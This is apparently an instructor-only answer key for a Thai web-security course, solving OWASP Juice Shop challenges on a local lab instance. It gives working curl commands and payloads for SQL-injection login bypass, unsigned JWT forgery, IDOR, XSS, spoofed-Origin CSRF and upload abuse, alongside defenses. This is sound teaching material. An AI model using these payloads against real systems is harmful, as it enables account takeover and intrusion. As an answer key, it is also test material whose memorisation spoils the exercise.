# Module 6 — Answer Key (instructor-only)

> **ห้ามแจกผู้เรียน** — มี payload/ขั้นตอนจริง ทุกข้อ **ยืนยันบน `http://127.0.0.1:3001`** แล้ว (image `v20.5.0`/`latest` 20.4.0-SNAPSHOT, `NODE_ENV=unsafe`)
> ตรวจสถานะ solved: `GET http://127.0.0.1:3001/api/Challenges/` (ดู field `solved`)
> payload XSS ที่ใช้ซ้ำทุกข้อ: `<iframe src="javascript:alert(` + backtick + `xss` + backtick + `)">`
> (ตัวเต็ม: อักขระ `<iframe src="javascript:alert(` ตามด้วย backtick-xss-backtick แล้ว `)">`)

## สถานะที่ยืนยันแล้ว (16/17 ผ่านทาง API/HTTP; DOM XSS เป็น browser-only)

| # | Challenge | ★ | id | วิธีที่ใช้ยืนยัน |
|---|---|---|---|---|
| 1 | Score Board | 1 | 75 | HTTP GET icon URL |
| 2 | Admin Section | 2 | 5 | HTTP GET icon URL |
| 3 | View Basket | 2 | 87 | REST IDOR |
| 4 | Manipulate Basket | 3 | 52 | REST duplicate-key |
| 5 | Login Admin | 2 | 45 | SQLi |
| 6 | Login Jim | 3 | 49 | SQLi |
| 7 | Login Bender | 3 | 47 | SQLi |
| 8 | Password Strength | 2 | 60 | known password |
| 9 | Unsigned JWT | 5 | 82 | forged token (**demo**) |
| 10 | DOM XSS | 1 | 20 | **browser only — ยังไม่ได้ลองใน browser (client-side WebSocket detection)** |
| 11 | Reflected XSS | 2 | 66 | REST |
| 12 | API-only XSS | 3 | 2 | REST |
| 13 | CSRF | 3 | 100 | curl + spoofed Origin (**demo**) |
| 14 | Upload Size | 3 | 83 | file-upload |
| 15 | Upload Type | 3 | 84 | file-upload |
| 16 | Error Handling | 1 | 27 | SQLi 500 |
| 17 | Deprecated Interface | 2 | 22 | xml upload |

---

## Case 1 — Broken Access Control

### 1.1 Score Board (75)
- **Browser:** เปิด `http://127.0.0.1:3001/#/score-board`
- **กลไกจริง (ที่ใช้ยืนยัน):** server solve เมื่อมี request URL ลงท้าย `/1px.png` โดยไม่มี `Referer`
  ```bash
  curl -s "http://127.0.0.1:3001/assets/public/images/padding/1px.png"
  ```
- **Defense:** ไม่มี "security by obscurity" — หน้า sensitive ต้องมี authz จริง ไม่ใช่แค่ไม่มีลิงก์

### 1.2 Admin Section (5)
- **Browser:** เปิด `http://127.0.0.1:3001/#/administration`
- **กลไกจริง:** request URL ลงท้าย `/19px.png` (ไอคอนของหน้า admin)
  ```bash
  curl -s "http://127.0.0.1:3001/assets/public/images/padding/19px.png"
  ```
- **Defense:** server-side route guard + RBAC; frontend guard เป็นแค่ UX

### 1.3 View Basket (87) — IDOR อ่าน
- login (บัญชีอะไรก็ได้) แล้วเรียก basket id ที่ไม่ใช่ของตัวเอง:
  ```bash
  TOK=... # token ของผู้ใช้ทั่วไป (bid เช่น 6)
  curl -s "http://127.0.0.1:3001/rest/basket/1" -H "Authorization: Bearer $TOK"
  ```
- **Defense:** ตรวจความเป็นเจ้าของ object ฝั่ง server (ownership check) ก่อนคืนข้อมูล

### 1.4 Manipulate Basket (52) — IDOR เขียน + mass assignment
- ช่องโหว่: `addBasketItem` เช็ค `BasketId` **ตัวแรก** กับ `user.bid` (กัน 401) แต่ **บันทึก** `BasketId` **ตัวสุดท้าย**
- ส่ง raw JSON ที่มี `BasketId` ซ้ำ: ตัวแรก = ตะกร้าของเรา, ตัวสุดท้าย = ตะกร้าเหยื่อ
  ```bash
  curl -s "http://127.0.0.1:3001/api/BasketItems/" -H "Authorization: Bearer $TOK" \
    -H 'Content-Type: application/json' \
    --data '{"ProductId":1,"BasketId":6,"BasketId":2,"quantity":1}'   # 6 = bid ของเรา, 2 = เหยื่อ
  ```
- **Defense:** ไม่ให้ client กำหนด owner id; ผูก basket จาก session; ไม่รับ duplicate key

---

## Case 2 — Authentication

### 2.1 Login Admin (45) — SQLi
```bash
curl -s "http://127.0.0.1:3001/rest/user/login" -H 'Content-Type: application/json' \
  --data '{"email":"'"'"' OR 1=1--","password":"x"}'
```
- ช่อง email = `' OR 1=1--` (password อะไรก็ได้) → login เป็นผู้ใช้แรก (admin)

### 2.2 Login Jim (49) / Login Bender (47) — SQLi เจาะจงคน
```bash
# Jim
--data '{"email":"jim@juice-sh.op'"'"'--","password":"x"}'
# Bender
--data '{"email":"bender@juice-sh.op'"'"'--","password":"x"}'
```
- email = `jim@juice-sh.op'--` / `bender@juice-sh.op'--` → comment ตัดการตรวจรหัสผ่านทิ้ง

### 2.3 Password Strength (60) — รหัสอ่อน
```bash
--data '{"email":"admin@juice-sh.op","password":"admin123"}'
```
- hash ของ admin คือ MD5 unsalted ของ `admin123` (`0192023a7bbd73250516f069df18b500`)
- **Defense:** bcrypt/argon2 + salt, บังคับความยาว/ความซับซ้อน, ตรวจกับ breach list, rate limit, parameterized query

---

## Case 3 — Sessions & Tokens

### 3.1 ตรวจ storage/cookie (DevTools)
- JWT เก็บใน `localStorage` key `token` (JS อ่านได้ → เสี่ยง XSS ขโมย token)
- decode payload ที่ jwt.io เห็น email/role/**password hash** — ข้อมูล sensitive ไม่ควรอยู่ใน token ที่ client อ่านได้

### 3.2 Unsigned JWT (82) — **instructor demo**
- forge token: header `{"alg":"none","typ":"JWT"}`, payload `{"data":{"email":"jwtn3d@juice-sh.op"},"iat":...}`, signature ว่าง (ลงท้ายด้วย `.`)
  ```bash
  TOKEN=$(python - <<'PY'
  import base64,json
  b=lambda o:base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
  print(b({"alg":"none","typ":"JWT"})+"."+b({"data":{"email":"jwtn3d@juice-sh.op"},"iat":1700000000})+".")
  PY
  )
  curl -s "http://127.0.0.1:3001/rest/user/whoami" -H "Authorization: Bearer $TOKEN"
  ```
- server verify ยอมรับ `alg: none` → solve
- **Defense:** pin algorithm (`algorithms:['HS256']`), ปฏิเสธ `none`, ตรวจ issuer/audience

---

## Case 4 — SQL Injection

### 4.2 Error Handling (27)
```bash
curl -s "http://127.0.0.1:3001/rest/products/search?q=test')"   # 500 + error ภายใน
```
- `')` ทำให้ SQL ใน search ไม่สมบูรณ์ → 500 เผย SQL/stack (คาบ A05 Injection + A10 Mishandling of Exceptional Conditions)
- **Defense:** parameterized query + error handler กลาง (ไม่ส่ง stack), log ฝั่ง server เท่านั้น

---

## Case 5 — XSS (payload ร่วม = iframe ด้านบน)

### 5.1 DOM XSS (20) — **browser only, ยังไม่ได้ลองใน browser**
- พิมพ์ payload `<iframe>` ลงช่อง search แล้ว Enter → `alert` เด้ง
- กลไก: frontend เขียนผลค้นหาลง DOM โดยไม่ encode; detection เป็น WebSocket event `verifyLocalXssChallenge`
  (จึงยืนยันผ่าน curl ไม่ได้ ต้องทำใน browser จริง)

### 5.2 Reflected XSS (66)
```bash
curl -s -G "http://127.0.0.1:3001/rest/track-order/$(python -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" '<iframe src="javascript:alert(`xss`)">')"
```
- **Browser:** หน้า track result รับ id แล้วสะท้อน payload → `alert`

### 5.3 API-only XSS (2)
```bash
# ต้องมี token admin
printf '%s' '{"description":"<iframe src=\"javascript:alert(`xss`)\">"}' > xss.json
curl -s -X PUT "http://127.0.0.1:3001/api/Products/1" -H "Authorization: Bearer $ADMIN" \
  -H 'Content-Type: application/json' --data @xss.json
```
- UI กรอง field นี้ แต่ REST endpoint ไม่ sanitize → payload ถูกเก็บลง description
- **Defense:** output encoding ตาม context, sanitize/validate ที่ server (ไม่ใช่แค่ UI), CSP

---

## Case 6 — CSRF / Upload / Misconfiguration

### 6.1 CSRF (100) — **demo ผ่าน API client**
```bash
curl -s "http://127.0.0.1:3001/profile" -b "token=$TOK" \
  -H "Origin: http://htmledit.squarefree.com" --data "username=csrfpwned"
```
- server solve เมื่อ `Origin`/`Referer` = `http://htmledit.squarefree.com` และ `username` เปลี่ยน
- **SameSite:** Chrome ปัจจุบันตั้ง `SameSite=Lax` default → cross-site POST form ไม่ส่ง cookie อัตโนมัติ
  CSRF auto-submit คลาสสิกจึงไม่ทำงานใน browser ยุคนี้ → ใช้ curl ปลอม `Origin` เพื่อ **พิสูจน์ว่า server ไม่มี CSRF protection**
- **Defense:** anti-CSRF token, ตรวจ `Origin`/`Sec-Fetch-Site` ฝั่ง server, SameSite cookie (defense-in-depth)

### 6.2 Upload Size (83)
```bash
head -c 150000 /dev/zero | tr '\0' 'A' > big.pdf
curl -s "http://127.0.0.1:3001/file-upload" -F "file=@big.pdf;type=application/pdf;filename=big.pdf"
```
- multer จำกัด 200 KB; challenge solve เมื่อ `file.size > 100000` → ไฟล์ 150 KB ผ่านด่าน แต่เกินเกณฑ์ที่ควรรับ

### 6.3 Upload Type (84)
```bash
printf 'x' > evil.exe
curl -s "http://127.0.0.1:3001/file-upload" -F "file=@evil.exe"
```
- allowed = pdf/xml/zip/yml/yaml; `.exe` ไม่อยู่ในรายการ → solve

### 6.4 Deprecated Interface (22)
```bash
printf '<?xml version="1.0"?><order><item>juice</item></order>' > test.xml
curl -s "http://127.0.0.1:3001/file-upload" -F "file=@test.xml;type=application/xml;filename=test.xml"
```
- อัปโหลด `.xml` → B2B interface เก่าที่ยังไม่ปิดสนิทรับไฟล์ (ตอบ 410 Gone แต่ solve)
- **Defense:** ตรวจชนิดด้วย magic bytes, จำกัดขนาดจริง, ปิด interface ที่เลิกใช้, เก็บไฟล์นอก webroot

---

## รีเซ็ตหลังสอน
```bash
docker restart m6-juice-shop   # Juice Shop เก็บ state ใน memory → progress ถูกล้างทั้งหมด
```
